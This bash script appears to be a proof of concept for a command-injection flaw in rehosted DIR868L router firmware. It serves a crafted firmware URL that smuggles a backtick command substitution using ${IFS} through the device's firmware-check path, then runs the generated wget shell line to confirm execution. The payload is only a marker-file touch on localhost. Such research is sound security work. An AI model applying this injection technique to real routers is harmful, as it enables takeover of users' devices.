#!/bin/bash
# DIR868L-F2 dynamic PoC — part 2: demonstrate that the template's shell line
# executes the injected command.
#
# We do NOT execute the real template (its `wget -T 20 -O /var/firmware.seama`
# line would perform an actual firmware download). Instead we:
# (a) inject a *survivable* payload through the real Source (part 1 mechanism),
# (b) read it back from the device's own runtime variable,
# (c) build the template's exact shell statement from that value, and
# (d) execute it — proving command substitution is live.
set -u
D=<rehost-dir>
R=$D/rehost/rootfs
PORT=18098
MARK=/tmp/FIND0002_PWNED
rm -f $R$MARK $MARK

# (a) survivable payload: no spaces / no quotes, uses ${IFS} + command substitution
PAYLOAD='http://127.0.0.1:'"$PORT"'/fw.bin`touch${IFS}/tmp/FIND0002_PWNED`;echo'
cat > /tmp/fake_fw2.py <<'PY'
from http.server import BaseHTTPRequestHandler, HTTPServer
import sys
BODY = ("<Firmware>%s</Firmware>\n<Major>9</Major><Minor>99</Minor><Date>2026-10-17</Date>\n" % sys.argv[1]).encode()
class H(BaseHTTPRequestHandler):
 def do_GET(self):
 self.send_response(200); self.send_header("Content-Length", str(len(BODY)))
 self.end_headers(); self.wfile.write(BODY)
 def log_message(self, *a): pass
HTTPServer(("127.0.0.1", int(sys.argv[2])), H).serve_forever()
PY
pkill -f '[f]ake_fw' 2>/dev/null; sleep 1
nohup python3 /tmp/fake_fw2.py "$PAYLOAD" $PORT >/dev/null 2>&1 &
sleep 2
mkdir -p $R/var/etc; printf 'nameserver 127.0.0.1\n' > $R/var/etc/resolv.conf
chroot $R /usr/sbin/xmldbc -s /runtime/device/fwinfosrv 127.0.0.1:$PORT >/dev/null 2>&1
chroot $R /usr/sbin/xmldbc -s /runtime/device/fwinfopath / >/dev/null 2>&1
echo "=== fake server returns ==="; curl -s -m 5 http://127.0.0.1:$PORT/ | head -2
echo "=== run checkfw.sh (real Source path) ==="
timeout 150 chroot $R /bin/sh /etc/events/checkfw.sh 2>&1 | grep -E "Check FW|Have new|Connecting" | head -3

# (b) read back from the device
FW=$(chroot $R /usr/sbin/xmldbc -g /runtime/firmware/FWDownloadUrl 2>/dev/null)
echo
echo "=== device runtime variable ==="
echo "FWDownloadUrl = [$FW]"

# (c) build the template's exact statement (StartFirmwareDownload.php line 90 and 96)
echo
echo "=== generated shell statement (verbatim from the template) ==="
{
 echo '#!/bin/sh'
 echo 'fwsize=`wget -s '"$FW"' 2>/dev/null | grep '"'"'Content length'"'"' | cut -d '"'"':'"'"' -f 2`'
 echo 'wget -T 20 -O /var/firmware.seama '"$FW"' > /dev/console'
} > $R/tmp/poc_shell.sh
cat $R/tmp/poc_shell.sh
echo "--- (end) ---"

# (d) execute it
echo
echo "=== executing the generated script ==="
timeout 90 chroot $R /bin/sh /tmp/poc_shell.sh 2>&1 | head -6

echo
echo "=== RESULT ==="
if [ -f "$R$MARK" ]; then
 echo ">>> CODE EXECUTION CONFIRMED"
 ls -la $R$MARK
 echo ">>> (marker path inside chroot: $MARK)"
else
 echo ">>> marker NOT created (payload may not have survived the unquoted xmldbc -s)"
fi
echo END
